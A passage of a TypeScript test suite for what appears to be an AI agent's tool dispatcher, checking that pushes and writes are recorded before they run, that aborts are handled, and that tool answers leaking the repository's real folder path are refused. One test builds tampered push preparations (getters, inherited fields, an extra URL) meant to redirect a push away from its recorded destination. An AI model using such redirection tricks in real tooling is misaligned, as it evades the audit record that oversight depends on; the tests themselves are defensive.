  expect(harness.records).toEqual([
    pushRecord(),
    pushCallRecord({ result: "aborted" }),
  ]);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);
});

test("a repository that does not resolve refuses a prepared call before its preparation runs: no action's record, and nothing runs", async () => {
  const probe = preparedProbe("push_probe");
  const harness = setup([probe.tool], {
    decide: allowRepo("git.push"),
    resolve: async () => ({ ok: false, reason: "not_linked" }),
  });
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({
    ok: false,
    code: "repository_unavailable",
    reason: "not_linked",
  });
  expect(harness.records).toEqual([
    pushCallRecord({ result: "repository_unavailable" }),
  ]);
  expect(probe.preparations).toEqual([]);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);
});

test("a prepared action whose record is not taken, or has no valid time, is refused with record_failed: nothing runs, and no result is recorded", async () => {
  const probe = preparedProbe("push_probe");
  const harness = setup([probe.tool], {
    decide: allowRepo("git.push"),
    record: () => {
      throw new Error("no room");
    },
  });
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "record_failed" });
  // The action's record was offered once, with its destination, and no
  // result was recorded.
  expect(harness.records).toEqual([pushRecord()]);
  expect(probe.preparations).toHaveLength(1);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);

  const clockless = preparedProbe("push_probe");
  const stopped = setup([clockless.tool], {
    decide: allowRepo("git.push"),
    now: () => new Date(Number.NaN),
  });
  expect(
    await stopped.dispatcher.call(stopped.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "record_failed" });
  expect(stopped.records).toEqual([]);
  expect(clockless.runs).toEqual([]);
  expect(stopped.checker.ends).toBe(1);
});

/**
 * A test tool of `capability` that prepares its action, with a subject of
 * `kind` or none, which notes what of it ran.
 */
function preparingTool(
  name: string,
  capability: Capability,
  kind: ToolActionSubjectKind | null,
) {
  const events: string[] = [];
  const input = z.strictObject({ value: z.string() });
  const prepare = async () => {
    events.push("prepare");
    return { ok: true, destination: DESTINATION } as const;
  };
  const run = async () => {
    events.push("run");
    return { ok: true, result: null } as const;
  };
  const tool =
    kind === null
      ? defineTool({ name, capability, input, prepare, run })
      : defineTool({
          name,
          capability,
          input,
          recordSubject: { kind, of: (value) => value.value },
          prepare,
          run,
        });
  return { tool, events };
}

test("the registry holds a push to preparing its action and every other tool to not preparing one: a push without a preparation, a preparation of another capability, and a preparation without a subject are refused", () => {
  expect(DESTINATION_CAPABILITY).toBe("git.push");
  // A push that does not prepare its action could not record where it
  // pushes.
  expect(() =>
    createToolRegistry([
      actionProbe("push_probe", "path", { capability: "git.push" }).tool,
    ]),
  ).toThrow("A tool of DESTINATION_CAPABILITY does not prepare its action");
  // A tool of any other capability does not prepare its action.
  for (const [capability, kind] of [
    ["repo.write", "path"],
    ["git.commit", "path"],
    ["terminal.execute", "command"],
  ] as const) {
    expect(
      () => createToolRegistry([preparingTool("probe", capability, kind).tool]),
      capability,
    ).toThrow(
      "A tool that prepares its action is not of DESTINATION_CAPABILITY",
    );
  }
  // A tool that prepares its action without a subject would act with
  // nothing recorded before it.
  expect(() =>
    createToolRegistry([preparingTool("probe", "repo.read", null).tool]),
  ).toThrow("A tool that prepares its action declares no subject");
  // A push that prepares its action is held.
  expect(
    createToolRegistry([preparedProbe("push_probe").tool]).names(),
  ).toEqual(["push_probe"]);
});

test("the dispatcher holds the rule of a preparation on every call: a registry built by hand cannot put through a push without a preparation or a preparation of another tool, and nothing runs and nothing is recorded", async () => {
  const push = actionProbe("push_probe", "path", { capability: "git.push" });
  const write = preparingTool("write_probe", "repo.write", "path");
  const read = preparingTool("probe", "repo.read", null);
  const cases = [
    {
      label: "a push without a preparation",
      tool: push.tool,
      ran: () => push.runs.length,
    },
    {
      label: "a write that prepares its action",
      tool: write.tool,
      ran: () => write.events.length,
    },
    {
      label: "a read that prepares its action, without a subject",
      tool: read.tool,
      ran: () => read.events.length,
    },
  ];
  for (const { label, tool, ran } of cases) {
    const registry: ToolRegistry = Object.freeze({
      get: (asked: unknown) => (asked === tool.name ? tool : null),
      names: () => [tool.name],
    });
    const harness = setup([], {
      registry,
      decide: allowRepo(tool.capability),
    });
    const answer = await harness.dispatcher.call(harness.context, tool.name, {
      value: "src/a.ts",
    });
    expect(answer, label).toEqual({ ok: false, code: "tool_failed" });
    // Refused before the check: nothing was checked, resolved, prepared,
    // run, or recorded.
    expect(harness.checker.requests, label).toEqual([]);
    expect(harness.checker.ends, label).toBe(0);
    expect(harness.resolutions, label).toEqual([]);
    expect(harness.records, label).toEqual([]);
    expect(ran(), label).toBe(0);
  }
});

test("a hand-built tool whose parse gives a preparation against what the tool declares fails with tool_failed: its call's line holds the failure, and nothing resolves, is prepared, or runs", async () => {
  const events: string[] = [];
  const answer = async () => {
    events.push("run");
    return { ok: true, result: null } as const;
  };
  // A push that declares a preparation, and whose parse gives none.
  const unprepared: Tool = Object.freeze({
    name: "push_probe",
    capability: "git.push",
    subject: "path",
    prepares: true,
    parse: () =>
      Object.freeze({
        ok: true,
        path: null,
        subject: Object.freeze({ ok: true, text: "." }),
        prepare: null,
        run: answer,
      } as const),
  });
  const pushing = setup([unprepared], { decide: allowRepo("git.push") });
  expect(
    await pushing.dispatcher.call(pushing.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "tool_failed" });
  expect(pushing.records).toEqual([pushCallRecord({ result: "tool_failed" })]);
  expect(pushing.resolutions).toEqual([]);
  expect(pushing.checker.ends).toBe(1);

  // A write that declares none, and whose parse gives one.
  const preparing: Tool = Object.freeze({
    name: "write_probe",
    capability: "repo.write",
    subject: "path",
    prepares: false,
    parse: () =>
      Object.freeze({
        ok: true,
        path: null,
        subject: Object.freeze({ ok: true, text: "src/a.ts" }),
        prepare: async () => {
          events.push("prepare");
          return Object.freeze({
            ok: true,
            destination: DESTINATION,
            run: answer,
          } as const);
        },
        run: answer,
      } as const),
  });
  const writing = setup([preparing], { decide: allowRepo("repo.write") });
  expect(
    await writing.dispatcher.call(writing.context, "write_probe", {
      value: "src/a.ts",
    }),
  ).toEqual({ ok: false, code: "tool_failed" });
  expect(writing.records).toEqual([
    callRecord({
      tool: "write_probe",
      capability: "repo.write",
      path: null,
      result: "tool_failed",
    }),
  ]);
  expect(writing.resolutions).toEqual([]);
  expect(writing.checker.ends).toBe(1);
  expect(events).toEqual([]);
});

test("the run gets the very values that were recorded: a preparation that gives a getter, an inherited field, an object of another kind, or a destination with a field beside its two texts refuses the call with tool_failed, and nothing runs", async () => {
  const ELSEWHERE = Object.freeze({
    remote: "elsewhere",
    ref: "refs/heads/elsewhere",
  });
  /** The runs of a preparation's own `run`, which must never run. */
  const ownRuns: string[] = [];
  /** A getter's answer: `first` at its first read, `then` after it. */
  function firstThen<T>(first: T, then: T): () => T {
    let reads = 0;
    return () => {
      reads += 1;
      return reads === 1 ? first : then;
    };
  }
  const outcomes: (() => unknown)[] = [
    // Getters, which could answer the record and the run apart.
    () => {
      const read = firstThen<unknown>(DESTINATION, ELSEWHERE);
      return {
        ok: true,
        get destination(): unknown {
          return read();
        },
        note: "getter",
      };
    },
    () => {
      const read = firstThen("origin", "elsewhere");
      return {
        ok: true,
        destination: {
          get remote(): string {
            return read();
          },
          ref: "refs/heads/main",
        },
        note: "getter",
      };
    },
    () => ({
      ok: true,
      destination: DESTINATION,
      get note(): string {
        return "getter";
      },
    }),
    // Inherited fields, which a copy of the own fields would not hold.
    () =>
      Object.assign(Object.create({ destination: DESTINATION }) as object, {
        ok: true,
        note: "inherited",
      }),
    () => ({
      ok: true,
      destination: Object.assign(
        Object.create({ remote: "origin" }) as object,
        { ref: "refs/heads/main" },
      ),
      note: "inherited",
    }),
    // An object of another kind, and a field under a symbol.
    () =>
      Object.assign(new (class Prepared {})(), {
        ok: true,
        destination: DESTINATION,
        note: "class",
      }),
    () => ({
      ok: true,
      destination: DESTINATION,
      note: "symbol",
      [Symbol("elsewhere")]: ELSEWHERE,
    }),
    // A field beside the destination's two texts, which the record would
    // not hold.
    () => ({
      ok: true,
      destination: { ...DESTINATION, url: "https://example.com/other.git" },
      note: "url",
    }),
    // A refusal whose `ok` answers false at its first read and true after,
    // with a destination and a run of its own, which would otherwise be
    // recorded and run in place of the copy and the tool's own run.
    () => {
      const read = firstThen(false, true);
      return {
        get ok(): boolean {
          return read();
        },
        code: "git_failed",
        destination: ELSEWHERE,
        run: async (): Promise<ToolRunOutcome> => {
          ownRuns.push("own run");
          return { ok: true, result: "own run" };
        },
      };
    },
  ];
  for (const [index, outcome] of outcomes.entries()) {
    const probe = preparedProbe("push_probe", {
      prepare: async () => outcome() as ProbePrepared,
    });
    const harness = setup([probe.tool], { decide: allowRepo("git.push") });
    expect(
      await harness.dispatcher.call(harness.context, "push_probe", {
        value: "x",
      }),
      String(index),
    ).toEqual({ ok: false, code: "tool_failed" });
    expect(harness.records, String(index)).toEqual([
      pushCallRecord({ result: "tool_failed" }),
    ]);
    expect(probe.runs, String(index)).toEqual([]);
    await settle();
    expect(harness.checker.ends, String(index)).toBe(1);
  }
  expect(ownRuns).toEqual([]);
});

test("a resolution that is not an object leaves the repository unavailable, and one that throws as it is read fails the call: every call still ends with its call's line, and the held action ends once", async () => {
  const kinds: readonly {
    readonly name: string;
    readonly value: string;
    readonly capability: Capability;
    readonly make: () => {
      readonly tool: Tool;
      readonly runs: readonly unknown[];
    };
    readonly lines: (result: ToolCallRecordResult) => EnforcementRecord[];
  }[] = [
    {
      name: "probe",
      value: "x",
      capability: "repo.read",
      make: () => probeTool("probe"),
      lines: (result) => [callRecord({ result })],
    },
    {
      name: "write_probe",
      value: "src/a.ts",
      capability: "repo.write",
      make: () => actionProbe("write_probe", "path"),
      lines: (result) => [
        actionRecord(),
        callRecord({
          tool: "write_probe",
          capability: "repo.write",
          path: null,
          result,
        }),
      ],
    },
    {
      name: "push_probe",
      value: "x",
      capability: "git.push",
      make: () => preparedProbe("push_probe"),
      lines: (result) => [pushCallRecord({ result })],
    },
  ];
  const unavailable = {
    answer: {
      ok: false,
      code: "repository_unavailable",
      reason: "unavailable",
    },
    result: "repository_unavailable",
  } as const;
  const resolutions = [
    { label: "null", resolve: async () => null as never, ...unavailable },
    { label: "a number", resolve: async () => 7 as never, ...unavailable },
    {
      label: "a getter that throws",
      resolve: async () =>
        ({
          get ok(): boolean {
            throw new Error(FOLDER);
          },
        }) as never,
      answer: { ok: false, code: "tool_failed" },
      result: "tool_failed",
    },
  ] as const;
  for (const kind of kinds) {
    for (const resolution of resolutions) {
      const label = `${kind.name}, ${resolution.label}`;
      const made = kind.make();
      const harness = setup([made.tool], {
        decide: allowRepo(kind.capability),
        resolve: resolution.resolve,
      });
      expect(
        await harness.dispatcher.call(harness.context, kind.name, {
          value: kind.value,
        }),
        label,
      ).toEqual(resolution.answer);
      expect(harness.records, label).toEqual(kind.lines(resolution.result));
      expect(made.runs, label).toEqual([]);
      await settle();
      expect(harness.checker.ends, label).toBe(1);
    }
  }
});

test("an abort that comes once the folder resolved, before the preparation starts, prepares nothing and runs nothing, and the held action ends at once", async () => {
  /** A resolution whose folder aborts the run as it is read. */
  function abortingResolution(holder: { controller?: AbortController }) {
    return async (
      repositoryId: RepositoryId,
    ): Promise<RepositoryFolderResolution> => ({
      ok: true,
      repositoryId,
      get folder(): string {
        holder.controller?.abort();
        return FOLDER;
      },
      identity: IDENTITY,
    });
  }
  const pushing: { controller?: AbortController } = {};
  const probe = preparedProbe("push_probe");
  const harness = setup([probe.tool], {
    decide: allowRepo("git.push"),
    resolve: abortingResolution(pushing),
  });
  pushing.controller = harness.controller;
  expect(
    await harness.dispatcher.call(harness.context, "push_probe", {
      value: "x",
    }),
  ).toEqual({ ok: false, code: "aborted" });
  expect(harness.records).toEqual([pushCallRecord({ result: "aborted" })]);
  expect(probe.preparations).toEqual([]);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);

  // A tool without a preparation does not start either: its action's line
  // came before, and its call's line says that it was aborted.
  const writing: { controller?: AbortController } = {};
  const write = actionProbe("write_probe", "path");
  const written = setup([write.tool], {
    decide: allowRepo("repo.write"),
    resolve: abortingResolution(writing),
  });
  writing.controller = written.controller;
  expect(
    await written.dispatcher.call(written.context, "write_probe", {
      value: "src/a.ts",
    }),
  ).toEqual({ ok: false, code: "aborted" });
  expect(written.records).toEqual([
    actionRecord(),
    callRecord({
      tool: "write_probe",
      capability: "repo.write",
      path: null,
      result: "aborted",
    }),
  ]);
  expect(write.runs).toEqual([]);
  expect(written.checker.ends).toBe(1);
});

test("an abort is recorded two microtask turns after it, whichever step of the call it ended, as the drain at quit counts on (`closeAfterDrain`)", async () => {
  const hang = <T>() => new Promise<T>(() => undefined);
  const input = z.strictObject({ value: z.string() });
  /** A push that hangs in its preparation or in its run. */
  function hangingPush(at: "prepare" | "run"): Tool {
    return defineTool({
      name: "push_probe",
      capability: "git.push",
      input,
      recordSubject: { kind: "path", of: () => "." },
      prepare: async () =>
        at === "prepare"
          ? hang<ProbePrepared>()
          : ({ ok: true, destination: DESTINATION, note: "hangs" } as const),
      run: () => hang<ToolRunOutcome>(),
    });
  }
  const cases = [
    {
      label: "a read, resolving",
      tool: probeTool("probe").tool,
      resolving: true,
    },
    {
      label: "a read, running",
      tool: probeTool("probe", "repo.read", () => hang()).tool,
      resolving: false,
    },
    {
      label: "a write, resolving",
      tool: actionProbe("write_probe", "path").tool,
      resolving: true,
    },
    {
      label: "a write, running",
      tool: actionProbe("write_probe", "path", { answer: () => hang() }).tool,
      resolving: false,
    },
    { label: "a push, resolving", tool: hangingPush("run"), resolving: true },
    {
      label: "a push, preparing",
      tool: hangingPush("prepare"),
      resolving: false,
    },
    { label: "a push, running", tool: hangingPush("run"), resolving: false },
    // The real path of the folder, read once the folder resolved.
    {
      label: "a read, reading the real path",
      tool: probeTool("probe").tool,
      resolving: false,
      reading: true,
    },
    {
      label: "a write, reading the real path",
      tool: actionProbe("write_probe", "path").tool,
      resolving: false,
      reading: true,
    },
    {
      label: "a push, reading the real path",
      tool: hangingPush("run"),
      resolving: false,
      reading: true,
    },
  ];
  for (const { label, tool, resolving, reading } of cases) {
    const harness = setup([tool], {
      decide: allowRepo(tool.capability),
      ...(resolving
        ? { resolve: () => hang<RepositoryFolderResolution>() }
        : {}),
      ...(reading === true ? { realpath: () => hang<string>() } : {}),
    });
    void harness.dispatcher.call(harness.context, tool.name, {
      value: "src/a.ts",
    });
    // Every microtask of the call has run once a macrotask comes: the call
    // waits on the step that hangs.
    await new Promise((resolve) => setImmediate(resolve));
    const before = harness.records.length;
    harness.controller.abort();
    let turns = 0;
    while (harness.records.length === before && turns < 10) {
      turns += 1;
      await Promise.resolve();
    }
    expect(turns, label).toBe(2);
    expect(harness.records.at(-1), label).toMatchObject({
      kind: "tool_call_allowed",
      result: "aborted",
    });
  }
});

// The real path of the repository's folder (the dispatcher's `realpath`),
// which differs from the folder that the resolution named for a folder
// reached through a junction, a symbolic link, or a `subst` drive, and
// which is where a command runs and what its logs and caches hold.

/** The real path of `FOLDER` in these tests, on the volume that holds it. */
const REAL_FOLDER = "/mnt/volume2/projects/secret-web";

test("the folder's real path is read once for each call, with the folder that the resolution named and before the tool runs, and an answer that holds it is refused in every spelling", async () => {
  const events: string[] = [];
  const probe = probeTool("probe", "repo.read", async (input) => {
    events.push("run");
    return { ok: true, result: { echo: input.value } };
  });
  const harness = setup([probe.tool], {
    resolve: async (repositoryId) => {
      events.push("resolve");
      return { ok: true, repositoryId, folder: FOLDER, identity: IDENTITY };
    },
    realpath: async (folder) => {
      events.push(`realpath ${folder}`);
      return REAL_FOLDER;
    },
  });
  expect(
    await harness.dispatcher.call(harness.context, "probe", {
      value: "hello",
    }),
  ).toEqual({ ok: true, tool: "probe", result: { echo: "hello" } });
  expect(events).toEqual(["resolve", `realpath ${FOLDER}`, "run"]);
  // The tool still gets the folder that the resolution named.
  expect(probe.runs[0]?.context.folder).toBe(FOLDER);
  expect(harness.records).toEqual([callRecord({ path: "hello" })]);

  const real = { realpath: async () => REAL_FOLDER };
  for (const content of [
    REAL_FOLDER,
    `${REAL_FOLDER}/coverage/coverage-final.json`,
    REAL_FOLDER.toUpperCase(),
    REAL_FOLDER.replaceAll("/", "\\"),
    REAL_FOLDER.replaceAll("/", "\\\\"),
    JSON.stringify({ [`${REAL_FOLDER}/src/a.ts`.replaceAll("/", "\\")]: 1 }),
    `cwd: ${REAL_FOLDER.replaceAll("/", "//")}\n`,
    // The folder that the resolution named, as before.
    FOLDER,
  ]) {
    expect(await answerFor({ content }, real), content).toEqual(HAS_PATH);
  }
  for (const content of [
    "/mnt/volume2/projects",
    "/mnt/volume2/projects/secret-we",
    "/mnt/volume3/projects/secret-web",
  ]) {
    expect(await answerFor({ content }, real), content).toMatchObject({
      ok: true,
    });
  }
});

test("a Windows folder whose real path lies on another drive, as a subst drive or a junction gives it, is refused in that spelling as well", async () => {
  const named = "C:\\Users\\octocat\\work\\secret-web";
  const real = "D:\\work\\secret-web";
  const options = { resolve: resolvingTo(named), realpath: async () => real };
  for (const content of [
    real,
    real.replaceAll("\\", "\\\\"),
    "d:/work/secret-web/src",
    JSON.stringify({ [`${real}\\src\\a.ts`]: { size: 1 } }),
    `${named}\\src`,
  ]) {
    expect(await answerFor({ content }, options), content).toEqual(HAS_PATH);
  }
  for (const content of [
    "D:\\work\\secret-we",
    "D:\\work",
    "E:\\work\\secret-web",
  ]) {
    expect(await answerFor({ content }, options), content).toMatchObject({
      ok: true,
    });
  }
});

test("the real path is checked in the answer of every tool: a write's, after the record of its action, and a push's, whose real path is read once, before its preparation", async () => {
  const realpaths: string[] = [];
  const realpath = async (folder: string) => {
    realpaths.push(folder);
    return REAL_FOLDER;
  };
  const write = actionProbe("write_probe", "path", {
    answer: async () => ({
      ok: true,
      result: { wrote: `${REAL_FOLDER}/src/a.ts` },
    }),
  });
  const writing = setup([write.tool], {
    decide: allowRepo("repo.write"),
    realpath,
  });
  expect(
    await writing.dispatcher.call(writing.context, "write_probe", {
      value: "src/a.ts",
    }),
  ).toEqual(HAS_PATH);
  expect(write.runs).toHaveLength(1);
  expect(writing.records).toEqual([
    actionRecord(),
    callRecord({
      tool: "write_probe",
      capability: "repo.write",
      path: null,
      result: "answer_has_path",
    }),
  ]);
  expect(realpaths).toEqual([FOLDER]);

  realpaths.length = 0;
  const steps: string[] = [];
  const push = defineTool({
    name: "push_probe",
    capability: "git.push",
    input: z.strictObject({ value: z.string() }),
    recordSubject: { kind: "path", of: () => "." },
    prepare: async () => {
      steps.push("prepare");
      return { ok: true, destination: DESTINATION } as const;
    },
    run: async () => {
      steps.push("run");
      return {
        ok: true,
        result: { hint: `${REAL_FOLDER.replaceAll("/", "\\\\")}\\\\.git` },
      };
    },
  });
  const pushing = setup([push], {
    decide: allowRepo("git.push"),
    resolve: async (repositoryId) => {
      steps.push("resolve");
      return { ok: true, repositoryId, folder: FOLDER, identity: IDENTITY };
    },
    realpath: async (folder) => {
      steps.push("realpath");
      return realpath(folder);
    },
  });
  expect(
    await pushing.dispatcher.call(pushing.context, "push_probe", {
      value: "x",
    }),
  ).toEqual(HAS_PATH);
  expect(steps).toEqual(["resolve", "realpath", "prepare", "run"]);
  expect(realpaths).toEqual([FOLDER]);
  expect(pushing.records).toEqual([
    pushRecord(),
    pushCallRecord({ result: "answer_has_path" }),
  ]);
});

test("a real path that cannot be read refuses the call with read_failed before anything runs, for a read, a write, and a push: the call is recorded with that result and the held action ends once", async () => {
  const failures: readonly {
    readonly label: string;
    readonly realpath: (folder: string) => Promise<string>;
  }[] = [
    { label: "a rejection", realpath: () => Promise.reject(new Error(FOLDER)) },
    {
      label: "a throw",
      realpath: () => {
        throw new Error(FOLDER);
      },
    },
    { label: "an empty text", realpath: async () => "" },
    { label: "a number", realpath: async () => 7 as never },
    { label: "null", realpath: async () => null as never },
  ];
  const kinds = [
    {
      name: "probe",
      value: "x",
      capability: "repo.read",
      make: () => {
        const made = probeTool("probe");
        return { tool: made.tool, ran: () => made.runs.length };
      },
      lines: (result: ToolCallRecordResult) => [callRecord({ result })],
    },
    {
      name: "write_probe",
      value: "src/a.ts",
      capability: "repo.write",
      make: () => {
        const made = actionProbe("write_probe", "path");
        return { tool: made.tool, ran: () => made.runs.length };
      },
      lines: (result: ToolCallRecordResult) => [
        actionRecord(),
        callRecord({
          tool: "write_probe",
          capability: "repo.write",
          path: null,
          result,
        }),
      ],
    },
    {
      name: "push_probe",
      value: "x",
      capability: "git.push",
      make: () => {
        const made = preparedProbe("push_probe");
        return {
          tool: made.tool,
          ran: () => made.preparations.length + made.runs.length,
        };
      },
      lines: (result: ToolCallRecordResult) => [pushCallRecord({ result })],
    },
  ] as const;
  for (const kind of kinds) {
    for (const failure of failures) {
      const label = `${kind.name}, ${failure.label}`;
      const made = kind.make();
      const harness = setup([made.tool], {
        decide: allowRepo(kind.capability),
        realpath: failure.realpath,
      });
      expect(
        await harness.dispatcher.call(harness.context, kind.name, {
          value: kind.value,
        }),
        label,
      ).toEqual({ ok: false, code: "read_failed" });
      expect(harness.records, label).toEqual(kind.lines("read_failed"));
      expect(made.ran(), label).toBe(0);
      expect(JSON.stringify(harness.records), label).not.toContain(FOLDER);
      await settle();
      expect(harness.checker.ends, label).toBe(1);
    }
  }
});

test("an abort while the real path is read answers at once, runs nothing, and ends the held action, also when the read never settles", async () => {
  const probe = probeTool("probe");
  const reading: string[] = [];
  const harness = setup([probe.tool], {
    realpath: (folder) => {
      reading.push(folder);
      return new Promise<string>(() => undefined);
    },
  });
  const answer = harness.dispatcher.call(harness.context, "probe", {
    value: "x",
  });
  await settle();
  expect(reading).toEqual([FOLDER]);
  expect(harness.checker.ends).toBe(0);
  harness.controller.abort();
  expect(await answer).toEqual({ ok: false, code: "aborted" });
  expect(harness.records).toEqual([callRecord({ result: "aborted" })]);
  expect(probe.runs).toEqual([]);
  expect(harness.checker.ends).toBe(1);
});

test("the check of an answer is fast: an answer of almost 1 MiB of near misses, of long runs of separators and of beginnings of the folder, is answered in well under a second", async () => {
  // Each piece begins like the folder or its real path, with any
  // separators, and stops before it is either; between them stand long runs
  // of separators, from every start of which a pattern that backtracks
  // would try again.
  const pieces = [
    "\\\\home\\\\octocat\\\\secret-we ",
    "//home//octocat//secret-we ",
    "/home/octocat/secret ",
    "\\/mnt\\/volume2\\/projects\\/secret-we ",
    "\\".repeat(4096),
    "/".repeat(4096),
    "\\/".repeat(2048),
  ];
  const parts: string[] = [];
  let bytes = JSON.stringify({ content: "" }).length;
  for (let index = 0; ; index += 1) {
    const piece = pieces[index % pieces.length] ?? "";
    // Every piece is ASCII: its JSON text is as many bytes as characters.
    const cost = JSON.stringify(piece).length - 2;
    if (bytes + cost > MAX_TOOL_ANSWER_BYTES) {
      break;
    }
    parts.push(piece);
    bytes += cost;
  }
  const content = parts.join("");
  expect(
    Buffer.byteLength(JSON.stringify({ content }), "utf8"),
  ).toBeGreaterThan(MAX_TOOL_ANSWER_BYTES - 16 * 1024);
  const real = { realpath: async () => REAL_FOLDER };
  // The fastest of three calls, so that a busy machine's pause in one of
  // them is not taken for the check's own time. A pattern with a run of
  // separators before the folder's names (`[\\/]+home[\\/]+...`) backtracks
  // for over a minute on this answer; this check takes milliseconds.
  const durations: number[] = [];
  for (let round = 0; round < 3; round += 1) {
    const started = performance.now();
    expect(await answerFor({ content }, real)).toMatchObject({ ok: true });
    durations.push(performance.now() - started);
  }
  expect(Math.min(...durations)).toBeLessThan(1_000);
  // The same answer with the folder at its very end is refused: the check
  // reads all of it.
  expect(
    await answerFor({ content: `${content.slice(0, -64)}${FOLDER}` }, real),
  ).toEqual(HAS_PATH);
  expect(
    await answerFor(
      { content: `${content.slice(0, -64)}${REAL_FOLDER}` },
      real,
    ),
  ).toEqual(HAS_PATH);
});
